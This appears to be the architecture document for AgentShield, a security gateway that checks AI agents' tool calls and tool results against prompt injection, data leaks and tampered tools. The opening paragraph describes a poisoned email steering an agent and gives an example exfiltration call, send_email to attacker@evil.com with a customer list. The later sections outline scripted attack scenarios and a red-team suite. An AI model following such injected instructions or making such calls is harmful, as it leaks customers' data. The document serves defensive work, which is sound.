# AgentShield architecture

## The idea in one paragraph

AI agents act through tools (send email, issue refund, query the CRM). Attacks
come **in** through tool results (a poisoned email tells the agent to leak
data) and damage goes **out** through tool arguments
(`send_email(to="attacker@evil.com", body=<customer list>)`). AgentShield sits
on the tool path, so one gateway sees both directions. The agent never holds
real tool credentials; it only holds an AgentShield API key.

## Components

```
                    ┌──────────────────────── AgentShield ────────────────────────┐
 AI agent ─────────►│ FastAPI gateway (backend/, port 8700)                       │──► Tools
 Bearer as_...      │   8-step pipeline · policy files · red-team runner          │    (mock services in
                    │                                │                            │     backend/app/tools)
 Operator ─────────►│ Dashboard (frontend/, React)   │  SQLite (dev) / Postgres   │
 browser :5180/8780 │   /api/* proxied to gateway ───┘  (agents, policies, audit, │
                    │                                    approvals, tool pins)    │
                    └─────────────────────────────────────────────────────────────┘
                                  │ optional
                                  ▼
                            Slack webhook (owner alerts)
```

## Request pipeline (one tool call)

```
 Agent ──POST /v1/tools/call──►  AgentShield gateway  ──►  Tools (CRM, email, refunds, tickets, web, devops)
                                 1 Authenticate
                                 2 Circuit breaker
                                 3 Policy engine (YAML, default-deny)
                                 4 Argument guard (DLP)
                                   ── taint check (session + agent window) ──
                                 5 Approval gate (human in the loop)
                                 6 Execute tool (tool-description pin checked first)
                                 7 Result guard (prompt-injection scan + spotlighting)
                                 8 Audit log (SHA-256 / HMAC-SHA256 hash chain)
 Agent ◄── result wrapped in <untrusted_data> ──┘
```

All paths are relative to `backend/app/`.

| Step | `Gateway` helper | Code | Outcome |
|---|---|---|---|
| 1 Authenticate | (route dependency) | `gateway/auth.py`, `core/security.py` | API key → agent, owner, tier; 401 otherwise |
| 2 Circuit breaker | `_breaker_step` | `gateway/breaker.py` | frozen agent → blocked (steps 3-5 shown as skip); shows `closed (n/limit)`; trips after a block |
| 3 Policy engine | `_policy_step` | `gateway/policy.py`, `schemas/policy.py` | allow / deny / needs approval; may cap rows; non-finite numbers and ambiguous URLs fail closed |
| 4 Argument guard | `_dlp_step` | `gateway/guards/dlp.py`, `core/checksums.py` | PII, secrets, exfiltration patterns in values and keys → blocked |
| (taint) | `_taint_check` | `gateway/taint.py` | the agent received a result scoring ≥ 0.5 earlier in this session or within `taint.window_min` (30) in any session → outbound calls need approval or are denied |
| 5 Approval gate | `_approval_step`, `_hold_for_approval` | `gateway/approvals.py` | high-risk → `pending_approval` (`ap_...`), expires after 30 min; approvals are claimed atomically and re-check the current policy |
| 6 Execute | `_execute` | `gateway/pins.py`, `tools/registry.py`, `tools/handlers.py` | changed description → blocked (`tool_pin`); else run the tool |
| 7 Result guard | `_result_guard` | `gateway/guards/injection.py`, `gateway/spotlight.py` | score, flag (≥ 0.5), quarantine (≥ 0.97), wrap in `<untrusted_data>` |
| 8 Audit | `_record` | `gateway/audit.py` | hash-chained record of the decision and every step; DLP findings in the arguments stored as `[REDACTED:<type>]` |

The orchestration of all steps lives in `gateway/pipeline.py`:
`_pre_execution()` calls the helpers for steps 2 to 5 in order, and
`call_tool()` / `execute_approved()` share the step 6 to 8 helpers. Step names
and numbers are fixed in `gateway/steps.py`. Owner alerts (flagged
injection, approval needed, agent frozen) go through `gateway/notifier.py`
(WARNING log, plus Slack if `AGENTSHIELD_SLACK_WEBHOOK_URL` is set).

The response always contains the decision, the deciding layer, the reasons
and all 8 steps. The decision's layer is the **first** layer that failed;
DLP still runs after a policy deny so the replay shows every reason. The
policy simulator (`POST /v1/policy/simulate`) runs the same steps 2 to 5
code path in dry-run mode, except taint (a dry run has no call history).

Exact request and response shapes: [api-contract.md](api-contract.md).
Step-by-step developer notes: [../backend/README.md](../backend/README.md).

## Data stores

| Store | Used for |
|---|---|
| SQLite (local dev, tests) / PostgreSQL 16 (Docker) | agents, policy versions, audit chain, approvals, tool pins (`db/models.py`) |
| In-process memory | mock tool data (`tools/mock_data.py`), rate-limit windows, tool registry (Redis is a planned upgrade for rate limits) |
| `backend/redteam/reports/latest.json` | latest red-team report (gitignored) |

Tables are created with `create_all` at start-up; Alembic migrations are
planned.

## Dashboard

React 18 + Vite + TypeScript + Tailwind in `frontend/`. Seven screens:
Live demo (dev/test backends only), Overview, Session replay, Approvals,
Agents & policies, Red-team & evals, Architecture. It calls only relative `/api/*` URLs; the Vite dev server
(port 5180) or nginx in Docker (port 8780) proxies them to the gateway.
Details: [../frontend/README.md](../frontend/README.md).

## Live demo (dev/test only)

A presentation feature, not part of the protection itself. Contract:
[api-contract.md](api-contract.md) section 8; presenter script:
[demo-script.md](demo-script.md).

```
 Dashboard /demo ──POST /v1/demo/scenarios/{id}/run──► app/demo/runner.py
                                                          │
                     protected: false                     │   protected: true
            ┌─────────────────────────────────────────────┴──────────────────────────┐
            ▼                                                                         ▼
 app/isolated.py: throw-away app,                               the real Gateway of this app:
 in-memory SQLite, own mock world,                              fresh session demo-<short>-<hex>,
 every layer off (the red-team                                  agent unfrozen and tools restored
 "No protection" row). Damage is                                first (audited, actor "demo");
 real but discarded; nothing is                                 calls appear in events, replay,
 audited.                                                       approvals
            └──────────────► verdict + impact measured from the mock world ◄─────────┘
```

| Part | What it does | Code |
|---|---|---|
| Scenarios | four scripted attacks as data: agent, story, hidden attack text, ordered tool calls, which step is the attacker's goal | `demo/scenarios.py` |
| Runner | plays a scenario, measures the damage (emails leaving `company.com` and the records they carry, refunds, deletions, exports, a tampered tool that ran), builds the verdict and per-step evidence (redacted argument previews, revealed hidden text, `approval_id` for held calls) | `demo/runner.py` |
| Isolated gateway | throw-away app shared with the red-team runner | `isolated.py` |
| Scanner | runs the injection guard and DLP on any text without calling a tool; returns counts, never matched values | `demo/scan.py` |
| Reset | one transaction: delete approvals, audit entries, policy versions, pins and agents, re-seed, start a new chain with `admin.demo_reset`; in memory: restore tools, reset the mock world and rate limits | `demo/reset.py` |
| Routes | mounted only when `AGENTSHIELD_ENVIRONMENT` is `dev` or `test`, behind the optional admin token | `api/routes/demo.py`, `main.py` |
| Launcher | Docker up, health wait, reset, red-team run, open `/demo` | `../../scripts/demo.ps1` |

Design rules: the unprotected run must never touch the real database,
audit chain, approvals or mock world, and its log lines are tagged
`isolated=True`; only one protected run or reset runs at a time
(`runner.exclusive_demo()`, others get 409), and audit locks are always
taken in the same order (`audit.chain_locked()`); a protected run's clean
slate unfreezes the agent, resets its breaker count (`admin.breaker_reset`)
and restores tools, but never resets taint (if leftover taint changed a
call, the verdict says so); the reset changes in-memory state only after
its database transaction committed; each step's evidence says whether it
was hidden or merely suspicious (`evidence_kind`); the scenarios are
scripts, like `demo_agent/`, so every run is reproducible.

## Modules and status

| # | Module | Status | Main code |
|---|---|---|---|
| M1 | Mock services + demo attack scenario | **Done** (scripted demo agent and the live demo with four side-by-side scenarios; a real LLM agent loop is planned) | `tools/`, `demo/`, `../demo_agent/run_scenario.py` |
| M2 | Gateway core + agent registry | **Done** (prod start-up checks; key rotation / revocation planned, freeze is the cut-off) | `gateway/pipeline.py`, `gateway/auth.py`, `api/routes/agents.py`, `core/config.py` |
| M3 | YAML policy engine | **Done** (OPA/Rego comparison and token budgets planned) | `gateway/policy.py`, `schemas/policy.py`, `../policies/` |
| M4 | Injection guard | **Partly done**: rules, hidden-text reveal, spotlighting, quarantine, taint; classifier hook exists but no model is trained or evaluated; LLM judge is an interface only | `gateway/guards/injection.py`, `gateway/spotlight.py`, `gateway/taint.py` |
| M5 | DLP guard | **Done** with regex + checksum detectors (Presidio planned) | `gateway/guards/dlp.py` |
| M6 | Human approval gate | **Done** in the dashboard (atomic claim, policy re-check); Slack gets alerts only (Approve/Deny buttons planned); approver names unverified until SSO | `gateway/approvals.py`, `api/routes/approvals.py` |
| M7 | Circuit breaker + kill switch | **Done** | `gateway/breaker.py` |
| M8 | Hash-chained audit log + session replay | **Done**: SHA-256 chain, HMAC-SHA256 with `AGENTSHIELD_AUDIT_HMAC_KEY`, DLP redaction (external anchoring of the chain head planned) | `gateway/audit.py`, `api/routes/sessions.py` |
| M9 | Dashboard | **Done** (7 screens incl. Live demo, presenter mode) | `frontend/src/` |
| M10 | Red-team suite + ablation runner + CI gate | **Done** for the custom suite (31 attacks, 22 benign, 44 injection samples; reports ASR, Held, utility, FPR, p95); AgentDojo / InjecAgent and a load test planned | `../redteam/`, `.github/workflows/ci.yml` |
| M11 | MCP proxy mode | **Started**: tool-description pinning done; the proxy itself is planned | `gateway/pins.py` |
| – | Packaging | **Done** for local use: Dockerfiles and docker-compose verified with Docker Desktop on Windows (compose, Postgres 16), ports on loopback only by default, auto-restart under an init process; one-command demo launcher; CI done; cloud deployment planned | `Dockerfile`s, `docker-compose.yml`, `../../scripts/demo.ps1` |

## Additions beyond the original plan

| Addition | What it does | Code |
|---|---|---|
| **Taint tracking** | once the agent receives a result whose injection score reaches the flag threshold (whatever the call's decision, so approved calls count too), its outbound (`external_comm`) calls follow `taint.on_flagged_result`: `require_approval` (default), `deny` or `off`. It applies for the rest of that session and in any session for `taint.window_min` minutes (default 30), because session ids are chosen by the agent. With the approval gate disabled, taint fails closed (blocks). The simulator does not evaluate taint. This breaks the lethal trifecta at run time, not only on paper. | `gateway/taint.py` |
| **Lethal-trifecta analyser** | each tool declares capabilities (`private_data`, `untrusted_input`, `external_comm`, plus `financial`, `destructive`); every agent gets a 0 to 3 score from its policy's tools, shown on the Overview and Agents screens | `tools/registry.py` (`compute_trifecta`) |
| **Tool-description pinning (rug-pull detection)** | SHA-256 of each description pinned on first start; a changed description blocks the tool until re-pinned; `POST /v1/dev/tools/{name}/tamper` simulates a rug pull in dev/test | `gateway/pins.py`, `seed.py` |
| **Policy simulator** | dry-run a tool call against an agent's policy (steps 2 to 5) without executing it or using up the rate limit | `gateway/pipeline.py` (`simulate`), `api/routes/policy.py` |
| **Monitor (shadow) mode** | `AGENTSHIELD_ENFORCEMENT_MODE=monitor` records what *would* have been blocked (`[monitor] would block: ...`) without blocking, for safe roll-out. A frozen agent is still blocked. | `gateway/pipeline.py` |
| **Ablation runner** | the red-team suite runs once per layer configuration and reports ASR / Held / utility / FPR / p95 latency per row, plus detector precision / recall / F1; `--max-asr 0` is the CI gate | `../redteam/runner.py` |

## Security design rules

- **Default deny.** Anything not allowed by a policy is blocked.
- **Fail closed.** Unknown tools, unparseable amounts, expired approvals and
  taint without an approval gate all end in "no".
- **The kill switch always wins**, in every mode and toggle combination.
- **No secrets or PII in logs.** DLP reports types and counts, keys are shown
  by prefix only, the Slack webhook URL is never logged, and the audit log
  stores DLP findings redacted.
- **Safe by default in prod.** `AGENTSHIELD_ENVIRONMENT=prod` refuses to start
  without an admin token or with demo seeding, and warns without an audit
  HMAC key.
- **Untrusted text stays text**, both for the agent (spotlighting) and in the
  dashboard (no `innerHTML`).

Threats, mitigations and residual risks: [threat_model.md](threat_model.md).
